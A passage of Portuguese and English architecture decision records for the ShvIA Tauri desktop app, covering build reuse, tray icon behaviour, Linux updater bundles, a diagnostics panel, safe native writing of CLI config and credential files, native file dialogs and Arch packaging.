o conteúdo muda** — se reescrevesse sempre, o passo 4 daria falso positivo eterno e o
reuso nunca aconteceria.

### A chave do updater é verificada no primeiro segundo

`check_updater_key` roda depois do `preflight`, antes de qualquer compilação. Além de
falhar em milissegundos em vez de minutos, a mensagem diz **onde a chave mora** — a do
Tauri diz apenas que ela falta.

- **`--no-sign` passou a significar o mesmo nos três SOs:** "build de teste, não
  publicável". Sem chave e com `--no-sign`, o build sai **sem artefato de updater**
  (via `--config '{"bundle":{"createUpdaterArtifacts":false}}'`) em vez de abortar.
  Antes o flag só afetava o `codesign` do macOS.
- **A chave é UMA para as três máquinas.** O par é único (ADR-022): a mesma chave que
  assina o release do macOS assina o do Linux e do Windows. A máquina Linux precisa
  dela no ambiente — não é uma chave por SO.

### Nota de bash: nada de array de argumentos

A chamada do `tauri build` tem quatro braços explícitos em vez de montar um array. O
bash do macOS é **3.2**, e ali `"${arr[@]}"` de array **vazio** com `set -u` aborta com
`unbound variable` (verificado nesta máquina). Mesmo motivo do `_sha256()`, que escolhe
entre `shasum` e `sha256sum`: sem ele o caminho de Linux morreria justamente na
verificação que o `--publish` existe para fazer.

### Consequências

- **Validação:** `bash -n` nos dois bashes (3.2 e 5.x), e o reuso exercitado **de
  verdade** — execução completa em **2s** em vez de recompilar, com o manifesto
  regenerado. As cinco decisões testadas em isolamento: reusa no estado bom; **não**
  reusa com `--force`, com fonte mais nova (arquivo novo em `src/`), com
  `version.md` divergente do manifesto, e com artefato corrompido de mesmo nome
  (sha256 divergente). O artefato foi restaurado e reconferido.
- **NÃO validado:** o caminho de Linux de ponta a ponta (não há build de Linux nesta
  máquina) e o `--config` que desliga o artefato de updater no `--no-sign`.
- **Efeito colateral aceito:** bumpar a versão invalida o reuso (passo 1), então o
  primeiro build de cada versão nova compila inteiro — que é o correto.

---

## ADR-024 — Bandeja/menubar, e fechar a janela deixa de encerrar o app

- **Data:** 28/07/2026 · **Status:** Aceito · **Item:** **D2** do
  [comparativo 9router × hermes](https://github.com/samirhvbr/shvia-web/blob/master/docs/comparativos/9router-hermes.md)
  · **Fecha o buraco de:** [ADR-011](#adr-011--notificações-nativas-dos-alertas-de-preço-ponte-via-canal-do-modo-code)

### Contexto

O ADR-011 entregou notificação nativa dos alertas de preço e resolveu, nas palavras
dele, "o caso do meio": **janela aberta, mas em segundo plano**. O caso de baixo ficou
aberto — **janela fechada**. Sem janela o app saía; sem app, nada notifica. O alerta só
chegava por **Telegram**, que era justamente a dependência que o ADR-011 quis dispensar.

Um alerta que só existe com a janela na frente do usuário não é alerta, é badge.

E havia um agravante que ninguém tinha escrito: **o comportamento divergia por SO**. No
macOS fechar a janela nunca encerrou o app (o ícone segue no Dock, e o `RunEvent::Reopen`
recria a janela). No Windows e no Linux, fechar mata o processo. Então o mesmo produto
entregava alerta com a janela fechada num sistema e não nos outros — **sem erro, sem
tela, sem log**. Só a notificação que não chega.

### Decisão

Três peças, e nenhuma resolve sozinha:

1. **Ícone de bandeja/menubar** (`tray.rs`, feature `tray-icon` do Tauri). Um processo
   que roda sem janela **e** sem ícone é um processo que o usuário mata no gerenciador
   de tarefas achando que é vírus.
2. **Fechar a ÚLTIMA janela recolhe** em vez de encerrar (`CloseRequested` →
   `prevent_close()` + `hide()`). É o que mantém o processo vivo para o alerta chegar.
3. **"Iniciar com o sistema"** (`tauri-plugin-autostart`): LaunchAgent no macOS, chave
   `Run` no Windows, `.desktop` em `~/.config/autostart` no Linux. É o que faz o app
   estar de pé depois do boot, quando ninguém lembrou de abri-lo.

#### `hide()`, não destruir

Recolher tem de devolver a janela **como ela estava**. Destruir e recriar no clique da
bandeja recarregaria a página remota: o usuário perderia a rolagem da conversa e pagaria
um page load para "voltar" de algo que nunca deveria ter saído.

#### Só a ÚLTIMA janela

O app é multi-janela (`Cmd+N`). Com duas abertas, `Cmd+W` fecha aquela ali, como em
qualquer app — recolher a primeira de duas seria um bug com cara de feature. A checagem
é `webview_windows().len() <= 1`, com `<=` e não `==` porque a contagem durante o
fechamento depende do SO, e **errar para o lado de recolher é melhor que errar para o
lado de sair devendo um alerta**.

#### Default LIGADO, com três saídas

`close_to_tray = true` por default não é agressividade: sem ele o item não entrega nada,
e é o comportamento que o macOS já tinha — o default faz os outros dois SOs pararem de
divergir. O incômodo conhecido ("app que não morre") é respondido de três jeitos, porque
um só não bastaria:

- **`Sair do ShvIA`** na bandeja e `Sair` no menu `Arquivo` — a saída de verdade
  continua a um clique. Os dois usam o `PredefinedMenuItem::quit`, que encerra pela via
  oficial do Tauri, não pelo caminho que interceptamos.
  > **23/09/2026: on Linux this was never true.** muda 0.19 supports only
  > Separator/Copy/Cut/Paste/SelectAll/About as predefined items on GTK and drops the rest
  > without an error, so neither `Sair` existed on Linux since 1.1.0 — with
  > `close_to_tray = true`, the only way out was killing the process, which skips
  > `RunEvent::Exit`. From 1.6.9 Linux uses plain items whose handlers call `app.exit(0)`
  > (the same official route); macOS and Windows keep the predefined ones. A ruler in
  > `lib.rs` keeps predefined quit/close-window out of Linux builds.
- **Aviso nativo na primeira vez**, uma única vez na vida da instalação. Sem ele a
  janela desaparece e a conclusão natural é "o app travou". Repetido, viraria ruído que
  o usuário aprende a ignorar — e ele precisa ser lido exatamente na primeira vez.
- **A preferência é desligável na própria bandeja**, onde a confusão acontece.

#### O estado é LIDO, não lembrado

O menu é reconstruído a cada mudança, consultando o estado real: `is_enabled()` do
autostart e o host configurado do [ADR-019](#adr-019--servidor-configurável-probe-no-rust-e-o-csp-que-destravou). Guardar cópias dos itens e
atualizá-las deixaria a bandeja **mentir** no dia em que algo mudasse por fora —
alguém apagando o LaunchAgent na mão, por exemplo. Bandeja que mostra estado errado é
pior que bandeja sem estado: a primeira faz o usuário confiar.

O menu mostra **`Servidor: <host>`** desabilitado no topo. Numa instalação on-prem,
"para qual servidor este app está apontando?" é a primeira pergunta de qualquer suporte,
e até aqui só o modal "Sobre" respondia.

#### Sem capability para a página remota

Igual ao updater ([ADR-022](#adr-022--auto-update-ligado-o-par-minisign-existe-e-o-updater-é-dirigido-pelo-rust)): o plugin de autostart é dirigido **só pelo
Rust**. Autostart alcançável pelo servidor deixaria um servidor comprometido decidir que
o app sobe com a máquina — o [ADR-001](#adr-001--base--shvterm-tauri-2-fork-claude-descartado) segue valendo.

#### `tray.json`, separado do `server.json`

Preferência da bandeja num arquivo próprio. O `server.json` é o **perímetro** (o host
que a navegação considera interno), e JSON corrompido lá é tela branca. Misturar
preferência cosmética no mesmo arquivo aumentaria as chances de mexer no que não pode
quebrar. Leitura nunca falha: ausente, ilegível ou com lixo cai no default.

### Consequências

- **A partir da 1.1.0 o app é residente.** Quem fechava a janela para "sair" agora
  precisa usar `Sair` — e é avisado na primeira vez.
- **Validado nesta máquina:** `cargo check`, `cargo clippy --all-targets` limpo,
  `cargo test` **27/27** (+5 novos), `npm run build`. Os testes novos cobrem a parte que
  falha em silêncio: um `unwrap_or(false)` no lugar do default desligaria o item inteiro
  sem erro nenhum, e o alerta de preço voltaria a não chegar.
- **NÃO validado:** o comportamento de bandeja em Windows e Linux (não há build desses
  SOs aqui) e o autostart de verdade nos três — exige instalar e reiniciar a máquina.
  O que dá para afirmar é que o plugin é o oficial e a leitura de estado é do próprio
  plugin, não uma cópia nossa.
- **Dívida de asset, não de código:** no macOS a barra de menus espera um ícone
  **template** (monocromático, que inverte com o tema). Usamos o ícone colorido do app:
  funciona e fica fora do padrão do sistema. Trocar é substituir o png.

## ADR-025 — No Linux o artefato de updater é o bundle INSTALADO, e o cliente diz qual

- **Data:** 2026-07-28 · **Status:** aceito · **Versão:** 1.1.1 · **Item:** D1
- **Contexto:** com a 1.1.0 publicada (macOS + Linux, os cinco artefatos assinados no
  manifesto), o macOS atualizava e o **Linux dizia "você já está na versão mais
  recente (1.0.3)"**. `curl` confirmou: `darwin-aarch64` → 200, `linux-x86_64` → 204.

### A causa, e por que o diagnóstico anterior estava errado

O `artefatoPara` do ShvIA (v2.74.0) procurava `.AppImage.tar.gz` no Linux. **Esse
arquivo não existe.** O tarball é o formato **legado**
(`createUpdaterArtifacts: "v1Compatible"`); com `true`, o Tauri 2 assina os bundles
direto. O build real da 1.1.0 no Linux imprimiu:

```
Finished 3 updater signatures at:
  ShvIA_1.1.0_amd64.deb.sig
  ShvIA-1.1.0-1.x86_64.rpm.sig
  ShvIA_1.1.0_amd64.AppImage.sig
```

Na ADR-023 eu atribuí o Linux em 204 ao `release-manifest.mjs` e "corrigi" o lado
errado. O manifesto sempre esteve certo. **A lição não é sobre AppImage:** eu li o
docblock do `install_appimage` do plugin, que desenha
`[App].AppImage.tar.gz → [App].AppImage`, e tratei um desenho **legado** como
requisito. O código três linhas abaixo desmente — `if infer::archive::is_gz(bytes)`
extrai, senão **grava os bytes direto**. Doc de dependência descreve o que já
existiu; o que decide é a saída do build, e ela estava na tela.

### Não bastava trocar o sufixo

O plugin despacha a instalação pelo bundle do app **em execução**:

```rust
match installer_for_bundle_type(bundle_type()) {
    Some(Installer::Deb) => self.install_deb(bytes),
    Some(Installer::Rpm) => self.install_rpm(bytes),
    _ => self.install_appimage(bytes),
}
```

Quem instalou pelo `.deb` e recebesse o AppImage quebraria — **depois** de baixar
tudo. Então o cliente informa o formato em `?bundle={{bundle_type}}`.

- **Na QUERY, não como segmento novo do path.** As instalações ≤ 1.1.0 já existem e
  continuam pedindo a rota antiga; um path novo as deixaria tomando **404** — erro no
  log, sem nada a fazer — em vez do **204** que elas sabem tratar. Query desconhecida
  o servidor antigo ignora, e o servidor novo trata a ausência como AppImage. O plugin
  substitui o placeholder na query igual ao path (verificado no `updater.rs` dele).
- **Ausente → AppImage**, não 204: é o formato portável e o mais provável de quem
  baixou do site. Quem instalou por `.deb` numa versão antiga atualiza à mão uma vez.
- **Bundle desconhecido também cai no AppImage.** Um cliente novo com bundle que o
  servidor não conhece não pode ficar sem update por causa de um rótulo.

### O teste que duplicava o que verificava

O `endpoint_tem_target_e_arch_no_mesmo_segmento` remontava o formato da URL à mão em
vez de chamar a função. Teste que copia o que verifica **passa verde com o endpoint
errado** — e era o caso: ele estava verde enquanto o Linux não atualizava. Extraí
`endpoint_para(base)` e o teste passou a exercitar a string de verdade.

### Consequências

- **Validação:** `cargo test` 29/29 (+2: bundle na query, base on-prem com porta) e
  `clippy` limpo aqui; `DesktopUpdateManifestTest` 22/22 (+5) no SHVIA-WEB (v2.86.6),
  cobrindo AppImage sem bundle (a regressão), `deb`, `rpm`, bundle desconhecido e
  "sem assinatura continua 204 mesmo com bundle certo".
- **NÃO validado:** o ciclo de update de Linux de ponta a ponta — exige publicar a
  1.1.1 e atualizar a partir da 1.1.0 numa máquina Linux. **O teste real é
  `curl {BASE}/api/v1/desktop/update/linux-x86_64/1.1.0?bundle=deb` devolver 200 com
  a URL do `.deb`**, e depois o menu Ajuda na máquina Linux.
- **Nota de operação:** o servidor precisa estar em ≥ 2.86.6 antes de a 1.1.1 ser
  publicada. Na ordem inversa nada quebra (o cliente novo manda uma query que o
  servidor antigo ignora e segue em 204), mas o Linux continua sem atualizar.

---

## ADR-025 — "Diagnóstico" verifica, o "Sobre" exibe

- **Data:** 28/07/2026 · **Status:** Aceito · **Item:** **D7** do
  [comparativo 9router × hermes](https://github.com/samirhvbr/shvia-web/blob/master/docs/comparativos/9router-hermes.md)

### Contexto

O modal "Sobre" já reunia build do desktop, versão do ShvIA no servidor, host e WebView,
com botão Copiar. Mas ele **exibe**: mostra o host configurado e não diz se aquele host
responde; mostra a versão e não diz se ela consegue se atualizar.

As três perguntas mais frequentes de suporte — "por que abre em branco?", "por que o
alerta de preço não chega?", "por que o Modo Code não responde?" — não tinham resposta
dentro do app. Todas exigiam alguém com terminal.

### Decisão

`Ajuda → Diagnóstico…`, vizinho do "Sobre" de propósito: quem procura um procura o
outro, e separá-los faria o usuário achar só o que não resolve.

**Veredito por item, em três níveis.** `ok` / `aviso` / `falha`, e a distinção importa:
`aviso` é o que **pode** atrapalhar (e às vezes é escolha do usuário), `falha` é o que
**está** quebrado. Colapsar os dois faria o painel gritar em situação normal, e painel
que sempre grita é painel que ninguém lê.

**Cada item existe porque corresponde a uma falha silenciosa.** O critério de inclusão
não foi "o que dá para medir", foi "o que hoje quebra sem avisar":

| Item | Como falha hoje, sem o painel |
|---|---|
| **Servidor alcançável** | janela abre em branco, ou a tarja offline aparece "sem motivo" |
| **Permissão de notificação** | o alerta de preço do [ADR-011](#adr-011--notificações-nativas-dos-alertas-de-preço-ponte-via-canal-do-modo-code) **nunca** chega, e nada acusa — nem log, nem erro |
| **Motor `anna`** | o Modo Code não responde e parece travado ([D5](#adr-021--o-anna-viaja-no-instalador-externalbin-e-o-empacotado-vence-o-do-path)) |
| **Local de instalação** | rodando de dentro do DMG, o auto-update **nunca** instala e o sintoma não aponta para a causa |
| **Bandeja criada** | com o [ADR-024](#adr-024--bandejamenubar-e-fechar-a-janela-deixa-de-encerrar-o-app) ligado, fechar a janela faria o app **desaparecer** |

O item do motor separa `found` de `version` porque o [ADR-021](#adr-021--o-anna-viaja-no-instalador-externalbin-e-o-empacotado-vence-o-do-path) já tinha
separado: binário que existe e não responde `--version` está corrompido ou sem permissão
de execução, e isso é **diferente** de binário ausente — a ação do usuário é outra.

**O relatório copiável é metade do item.** Diagnóstico que o usuário tem de
**transcrever** é diagnóstico que chega errado. O texto tem uma linha por item, com
`[ok]`/`[!]`/`[ERRO]` e a dica indentada, e cabe numa mensagem.

O botão tem **fallback para `execCommand('copy')`**: o WebKitGTK recusa a
`navigator.clipboard` sem permissão explícita, e sem esse caminho o botão que É metade do
item não faria nada em um dos três SOs.

**Resumo antes da lista.** "Tudo em ordem" ou "N pontos de atenção". Quem abre o painel
quer saber *se* tem algo errado antes de ler sete linhas; sem o resumo, o painel obriga a
auditar a lista para descobrir.

**Nada de comando novo exposto à página.** Os dados são resolvidos no Rust e embutidos
como JSON num `eval` autocontido — mesmo desenho do modal "Sobre". O
[ADR-001](#adr-001--base--shvterm-tauri-2-fork-claude-descartado) segue valendo: um servidor comprometido não ganha um `invoke` que
enumera caminhos de arquivo do host.

### Um bug do ADR-024 que este item revelou

Escrever a verificação da bandeja expôs uma combinação perigosa que o D2 tinha
introduzido: **em ambiente sem host de bandeja** (algumas sessões GNOME precisam de
extensão), o ícone não aparece — e com "fechar mantém rodando" ligado por default,
fechar a janela esconderia o app **sem volta**: nem janela, nem ícone.

Corrigido no mesmo commit: quando `tray::instalar` falha, o `setup` chama
`tray::desligar_recolher`. O painel reporta a combinação; o `setup` a evita antes de
acontecer.

Vale registrar o mecanismo: o bug não apareceu ao escrever o D2 nem em teste nenhum —
apareceu ao ter de **explicar por escrito** o que o painel checaria e por quê.

### Consequências

- **Validado aqui:** `cargo check`, `cargo clippy --all-targets` limpo, `cargo test`
  **32/32** (3 novos). Os testes cobrem o que quebraria calado: valor com `"` escapado no
  JSON embutido (caminho com aspas fecharia a string e o modal não abriria, sem erro), a
  grafia minúscula do veredito (é contrato entre o Rust e o CSS) e **todo placeholder do
  modal tendo um `.replace`** — esquecer um faz a string `__SHVIA_OS__` vazar para a tela.
- **NÃO validado:** a aparência do painel (não há build gráfico aqui) e o item da bandeja
  em Windows/Linux. O caminho de falha do `permission_state` também não foi exercitado —
  exige negar a permissão no SO.
- **Fica de fora:** verificar a **versão mínima exigida pelo servidor**. Ela é comparada
  no [ADR-018](#adr-018--gate-de-versão-clienteservidor-avisa-nunca-bloqueia), em JS, contra o `/api/v1/version`; trazer isso para o Rust
  duplicaria a regra de comparação — que é justamente onde o ADR-018 registra o erro
  clássico de comparar versão como string. Melhor um lugar só.

---

## ADR-026 — A config de CLI é escrita pelo nativo; a página só propõe valores

> **Security update (2026-10-15):** the original backup and permission policy below
> is superseded by [Credential-file replacement](#credential-file-replacement-2026-10-15).

- **Data:** 28/07/2026 · **Status:** Aceito · **Item:** **D3** do
  [comparativo 9router × hermes](https://github.com/samirhvbr/shvia-web/blob/master/docs/comparativos/9router-hermes.md)

### Contexto

O ShvIA-WEB **gera** a configuração de CLI desde a 2.41.0 (Conta → "Conectar meu CLI"):
escolhe cliente e modelo, mostra o trecho pronto, botão Copiar. O que faltava era o passo
em que a maioria desiste — **descobrir onde colar**. Cada cliente guarda a config em outro
lugar, e um JSON colado por cima apaga o que a pessoa já tinha.

Escrever arquivo no host a pedido de uma página remota é, no entanto, exatamente o tipo de
privilégio que o [ADR-001](#adr-001--base--shvterm-tauri-2-fork-claude-descartado) nega. A pergunta do item não era "como escrever", era
**"quanta autoridade a página ganha"**.

### Decisão

**A página manda VALORES; o Rust monta o arquivo.** Chegam `client`, `baseUrl`, `apiKey` e
`model` — nunca o caminho, nunca o conteúdo. O destino sai de uma **lista fechada** no
nativo e o JSON é montado aqui.

É a diferença entre *"a página propõe uma configuração"* e *"a página escreve um arquivo
arbitrário no seu computador"*. O `saveFile` da ponte aceita bytes da página porque ali o
destino é escolhido pelo usuário num diálogo de salvar; aqui o destino é um arquivo de
configuração **que já existe e importa**.

O canal é a ponte do Modo Code, que já é gated pelo token de sessão (só páginas de
`SERVER_HOSTS` o recebem; iframe cross-origin não). Não há comando novo no
`invoke_handler` — o ADR-001 continua intacto.

#### A validação que mais importa: a base tem de ser o NOSSO servidor

Um servidor comprometido que pudesse escolher a `baseUrl` configuraria o Claude Code do
usuário para falar com **um terceiro** — e ele nunca notaria, porque o CLI continuaria
funcionando. Todo o tráfego de código dele, com prompts e trechos de repositório, passaria
pelo atacante.

A base é conferida contra o **mesmo perímetro da navegação** (`is_server_host`): a lista
embutida mais o servidor configurado pelo dono da máquina (item D4). Uma segunda lista
aqui divergiria da primeira no dia em que um host novo entrasse.

#### Confirmação nativa, com o caminho à vista

Antes de gravar, diálogo do SO com o caminho exato. A página propõe; **só a pessoa
autoriza**. Sem isso, "o servidor escreve arquivos no seu computador" seria uma frase
verdadeira sobre este código. A chave de API **não** entra no diálogo: ela não acrescenta
nada à decisão e um print de tela vazaria a credencial.

#### Detecta, mescla, desfaz

- **Detecta:** o diretório do cliente tem de existir. Criar `~/.continue/` para quem não
  usa o Continue é sujeira que ninguém pediu — e a ausência da pasta é o sinal mais
  confiável de "não instalado" que existe sem varrer o sistema.
- **Mescla:** mexe **só no que é nosso** — a entrada de modelo com `title: "ShvIA"`, ou as
  três variáveis `ANTHROPIC_*`. O resto do arquivo volta intacto. Sobrescrever apagaria a
  configuração de outros provedores, e o pior é que **funcionaria**: nenhum erro, e a
  pessoa descobriria depois. O `retain` pelo título também torna reexecutar **idempotente**
  em vez de acumular uma entrada por clique.
- **Desfaz:** cópia `.shvia-bak` antes de gravar, com nome fixo (um `.bak` por gravação
  encheria a pasta, e o que se quer desfazer é sempre a última). O caminho volta na
  resposta, porque backup que o usuário não sabe que existe não desfaz nada.

**JSON inválido aborta em vez de sobrescrever.** Um `config.json` que a pessoa estava
editando e deixou com uma vírgula sobrando não pode ser trocado por um arquivo novo: ela
perderia tudo, e o backup não a salvaria — ela não sabe que existe um.

#### Três clientes, e os outros três ficam fora com motivo

O gerador da web cobre seis. Só três produzem **arquivo**:

| Cliente | Destino | Por quê |
|---|---|---|
| `continue` | `~/.continue/config.json` | caminho documentado e estável |
| `claude-code` | `~/.claude/settings.json` → `env` | é o jeito **permanente**; o trecho que a web mostra manda editar o `~/.zshrc` na mão |
| `env` | `~/.shvia/env.sh` | arquivo **nosso**, para `source` |

`curl` é um comando. **`cline` e `roo` são instruções** para a tela de ajustes da extensão
— e mesmo que não fossem, a config deles mora no `globalStorage` de uma extensão do VS
Code, cujo caminho varia por sabor de editor (Code, Insiders, Cursor, VSCodium) e por
versão da extensão. Escrever ali no escuro corromperia o editor de alguém.

**Não tocamos no `.zshrc`.** Mexer no shell de alguém é invasivo, e desfazer viraria
adivinhar qual linha era nossa. Daí o `~/.shvia/env.sh` com o `source` explicado no
cabeçalho.

**Values as shell words (1.38.8, 2026-11-09).** `env.sh` is run by the person's shell, so a
value the page sends is code there unless it is quoted for that shell. Until 1.38.8 the base
and the key went between double quotes, where `$(…)` and backticks run, and the model went
into a comment line that a line break would end. A script running on the server's origin (the
actor F-12 names, ADR-031) could therefore put a command into the person's next `source`, and
the dialog showed only the path. Now every value is a single-quoted shell word (a `'` is
written as `'\''`), every client refuses a value with a line break or another control
character, and the native dialog names the server and the model as well as the path. The key
stays out of the dialog. Test: `o_env_sh_devolve_os_valores_sem_executar_nada`, which sources
the file in a real `sh`.

#### Arquivo novo com credencial nasce `0600`

Em arquivo que **já existia** não mexemos na permissão: mudar o modo de um arquivo de
configuração de alguém é atrevimento e pode quebrar o que o lê com outro usuário.

#### Credential-file replacement (2026-10-15)

CLI configurations can contain keys for ShvIA and other providers. Creating an adjacent
`.shvia-bak` retained a second plaintext credential file, and writing directly could
truncate the only working configuration on failure. The earlier backup and permission
policy above is retained as the historical decision, with these changes:

- The previous contents are held in memory for merging and for detecting changes while
  native consent is open. A missing file is distinguished from unreadable files, invalid
  UTF-8, directories and symbolic links. Invalid JSON still aborts the merge.
- No new `.shvia-bak` is created or updated. Existing backups are left untouched; this
  change does not scan or delete the user's files. The bridge keeps `backup: null` for
  compatibility, and the native consent dialog no longer promises a retained backup.
- The complete new file is written to an exclusive temporary on the same filesystem,
  synced and renamed over the destination. Errors before replacement preserve the
  original and attempt to remove the temporary. A changed or newly created destination
  detected before replacement aborts the request and asks for consent again.
- Unix files are private (`0600`) before credential bytes are written, including when
  replacing an older `0644` configuration. On macOS, the temporary file is created inside
  a new staging directory after its inherited ACL has been removed; this prevents an
  inherited ACL from exposing an otherwise `0600` file. On Windows, `CREATE_NEW` receives
  a protected DACL granting full access only to the owner and SYSTEM. The replacement
  retains those permissions rather than the old destination's broader permissions.
- Symbolic-link components and Windows reparse points (including junctions) are rejected.
  Unix directory descriptors anchor reading, staging and replacement. Windows directory
  handles deny delete sharing while the operation runs. Dotfile managers that configure
  these files through symbolic links must use a regular configuration file for this action.

The original remains available until the rename succeeds; there is no persistent undo
copy after success. This is not a lock against another process editing the same file at
the exact instant of replacement. An abrupt process or machine stop can leave a private
staging file; the application does not search for or remove files from earlier runs.

Focused regression tests cover preservation of unrelated settings, failures after partial
writes, existing backups, consent-time edits and file creation, invalid files and link
rejection. Platform-specific tests inspect macOS inherited ACLs and Windows protected
DACLs before writing any credential bytes. Compilation and these filesystem tests do not
replace acceptance of the native dialog and a real CLI connection in an installed app.

### Consequências

- **A metade web entra junto** (SHVIA-WEB): um botão "Gravar no meu computador" que só
  aparece **no desktop** e **nos três clientes que têm arquivo** — botão que só explica que
  não funciona é pior que botão nenhum. O campo da chave é limpo assim que serve: deixá-la
  num input é deixá-la num print de tela.
- **Validado aqui:** `cargo check`, `cargo clippy --all-targets` **sem um aviso**,
  `cargo test` **41/41** (9 novos), `node --check` e `php -l` na metade web. Os testes
  cobrem a mesclagem (preserva outros provedores, idempotente), o abort em JSON inválido, a
  lista fechada de clientes, o destino sempre dentro do home e o perímetro da base.
- **NÃO validado:** a gravação de verdade e o diálogo (exigem build gráfico) e o caminho
  de Windows — `~/.continue/config.json` existe lá, mas o `0600` é `#[cfg(unix)]` e o
  equivalente de ACL no Windows não foi feito.
- **Fica de fora:** Cline e Roo Code, por escrito acima. Detectar o `globalStorage` do
  VS Code com segurança é um item maior que este.

---

## ADR-027 — O diálogo de arquivo é nativo, e a última pasta é estado do dispositivo

- **Data:** 03/08/2026 · **Status:** Aceito

### Contexto

Anexar arquivo ao projeto (e à mensagem) sempre foi `<input type="file">` na página. O
`<input>` **não deixa escolher a pasta inicial** — quem decide é a WebView, e no WebKitGTK
ela abre nos favoritos/atalhos toda vez. Quem anexa `biblia.md` e em seguida quer
`roteiro.md`, ao lado, refaz o caminho inteiro na segunda vez. Relatado em 03/08/2026 sobre
um projeto com nove arquivos na mesma pasta.

Não há conserto possível no web: a pasta inicial não é exposta ao HTML por decisão de
segurança dos navegadores, e não deveria ser mesmo.

### Decisão

**A casca abre o diálogo (`pickFiles`) e devolve os BYTES; a página faz o upload.**

É o desenho do `saveFile` ([ADR-026](#adr-026--a-config-de-cli-é-escrita-pelo-nativo-a-página-só-propõe-valores) segue a mesma linha: o nativo executa, a
página propõe) na direção contrária. A alternativa — devolver caminhos e o Rust subir o
arquivo — foi descartada pelo mesmo motivo de sempre: a sessão autenticada mora na WebView,
e mandar o token de sessão para o lado nativo é privilégio que o [ADR-001](#adr-001--base--shvterm-tauri-2-fork-claude-descartado) nega.

**A última pasta é estado do DISPOSITIVO,** em `ultimas-pastas.json` no `app_config_dir`,
ao lado do `modo-code-bindings.json`. Não sobe para o servidor e não segue a pessoa para
outra máquina — "onde eu estava no meu Linux" não é um fato sobre a conta.

**Uma chave por propósito** (`arquivos`, `pasta`, `salvar`): a pasta de onde se anexa
contexto raramente é a pasta onde se salva um artefato ou a que se vincula a um projeto de
código. Uma chave só faria os três se atrapalharem em rodízio.

Detalhes que a implementação precisa manter:

- **Caminho morto é ignorado.** Pasta removida/desmontada desde a última vez: alguns
  backends de diálogo abrem VAZIOS em vez de cair no default, o que é pior que não lembrar.
- **`pickFolder` guarda o PAI** da pasta escolhida. Quem escolheu `~/x/TDAH` quase sempre
  volta para escolher outro projeto em `~/x`, não para entrar de novo no TDAH.
- **Arquivo acima de 10 MB sai em `skipped`,** não derruba a seleção inteira. O teto é o
  mesmo `MAX_FOLDER_FILE_BYTES` do servidor — recusar aqui é economizar um upload que ia
  falhar lá.

### Consequências

- **A metade web entra junto** (SHVIA-WEB 2.91.8): três pontos de escolha de arquivo
  passam a preferir a ponte — anexo do compositor, arquivos do projeto, e o "Escolher outra
  imagem" do card de erro. Sem ponte, ou com casca velha (sem `pickFiles` no dispatch), cai
  no `<input type="file">` de antes.
- **Exige build novo do desktop.** Até o usuário atualizar, a metade web usa o fallback e
  nada quebra.
- **`saveFile` ganhou a mesma memória** — salvar dois artefatos seguidos também obrigava a
  refazer o caminho.
- **Validado aqui:** `cargo check` limpo. **NÃO validado:** o diálogo de verdade e a
  gravação do `ultimas-pastas.json` (exigem build gráfico), e o comportamento do
  `set_directory` no macOS/Windows — só o WebKitGTK do Linux foi raciocinado.
- **Fica de fora:** filtro de extensão no diálogo nativo. O `<input>` tem um `accept=` com
  60 extensões; replicá-lo em `add_filter` sem manter os dois em sincronia daria uma lista
  que mente. O servidor valida de qualquer forma.

### Two windows, one file (1.46.25, J5)

Until 1.46.24, `grava_ultima_pasta` read `ultimas-pastas.json`, changed its key and wrote the whole map back with
`std::fs::write`, with no lock. Each window opens its own dialogs. Attaching in window A and saving in window B at
almost the same moment made both read the same map, and the second write dropped the key the first had just written.
The next attachment then opened at the old folder. A file that could not be parsed was read as an empty map and
overwritten with one key, so every other key was lost. And `std::fs::write` truncates before writing, so an
interrupted write left a blank or half-written file.

Since 1.46.25 the preference is written the way the fence's files are (`cerca/persistencia.rs`, F07/D22):

- **One process-wide lock** (`ULTIMAS_PASTAS`, its own, not the fence's) around the read, the change of one key and
  the write. The app is single-instance, so this process is the only writer.
- **Atomic replacement** with `gravar_atomico`: a new file beside it, flushed, renamed over it. A reader sees the old
  map or the new one.
- **The format is unchanged,** a JSON object of path strings. Every other key is kept, including keys this version
  does not know.
- **A missing file starts a map with the first valid choice.** A valid object, `{}` included and one after a UTF-8
  byte order mark, gets that one key, and every other key is kept.
- **An existing file is left as it was, byte for byte,** when it is:
  - blank: zero bytes, only spaces, tabs or line breaks, a lone byte order mark, or one followed by blanks;
  - malformed, not an object, or unreadable;
  - impossible to replace.

  A blank file stops the update before the atomic write, so no temporary file is created. The dialog opens where the
  file still points, or at the system's default while there is no valid preference. Since 1.46.26 (J5 round 2):
  1.46.25 started a map over a blank file, and the first version of this paragraph said so.
- **It stays secondary.** A write that does not happen never changes what the dialog answered.

The moments are unchanged:

- **`arquivos`:** after the success reply is handed over. A cancel or an expiry writes nothing.
- **`salvar`:** after the file is written. This covers the pentest report's PDF too.
- **`pasta`:** the chosen folder's parent, before the authorization, so a failed authorization still reopens there.
  It only positions the dialog; the authorization keeps its own flow.

A folder that was removed or unmounted is still skipped on reading, so the dialog falls back to the system's default.

---

## ADR-028 — No Arch, quem atualiza o app é o pacman; o auto-update se cala

- **Data:** 05/08/2026 · **Status:** Aceito

### Contexto

A máquina de desenvolvimento do Samir passou a ser Arch Linux, e o `build-local.sh`
só sabia falar Debian: o preflight sugeria `apt-get install` (comando que não existe
lá) e o pacote pacman saía de uma conversão do `.deb` por `fpm` — desenho feito para
gerar pacote de Arch **sem ter um Arch**, que deixa de fazer sentido quando o build
roda num.

Ao ligar o pacote no `--publish`, apareceu a pergunta que decide o desenho: um app
instalado por pacman se atualiza sozinho, como no macOS e no Windows?

**Não.** Verificado no fonte do `tauri-plugin-updater` 2.10.1:

- `bundle_type()` (`tauri-utils`) lê um marcador que o **bundler grava no binário**
  por binary-patching. Os valores possíveis são `Deb`, `Rpm`, `AppImage`, `Msi`,
  `Nsis`. **Não existe variante pacman,** e o enum `Installer` também não tem.
- `install_inner` despacha `Deb → dpkg -i`, `Rpm → rpm -U`, e **todo o resto cai no
  `install_appimage`**, que sobrescreve o executável em execução.

Os dois finais possíveis para um pacote Arch, portanto:

| Pacote montado a partir de | Marcador | O que acontece no update |
|---|---|---|
| payload do `.deb` | `DEB` | pede `?bundle=deb`, baixa ~80 MB e roda `pkexec dpkg -i` — **não há dpkg no Arch**. Com dpkg do AUR seria pior: arquivo Debian em sistema pacman, fora do banco de pacotes |
| binário cru | `UNK` | cai no `install_appimage` e tenta sobrescrever `/usr/bin/shvia-desktop`. Root-owned → nega; como root, corrompe o pacote instalado |

Não é um bug a corrigir: é o modelo do Arch. Em `/usr` quem manda é o gerenciador de
pacotes, e um app que se reescreve ali sai do banco de dados do pacman.

### Decisão

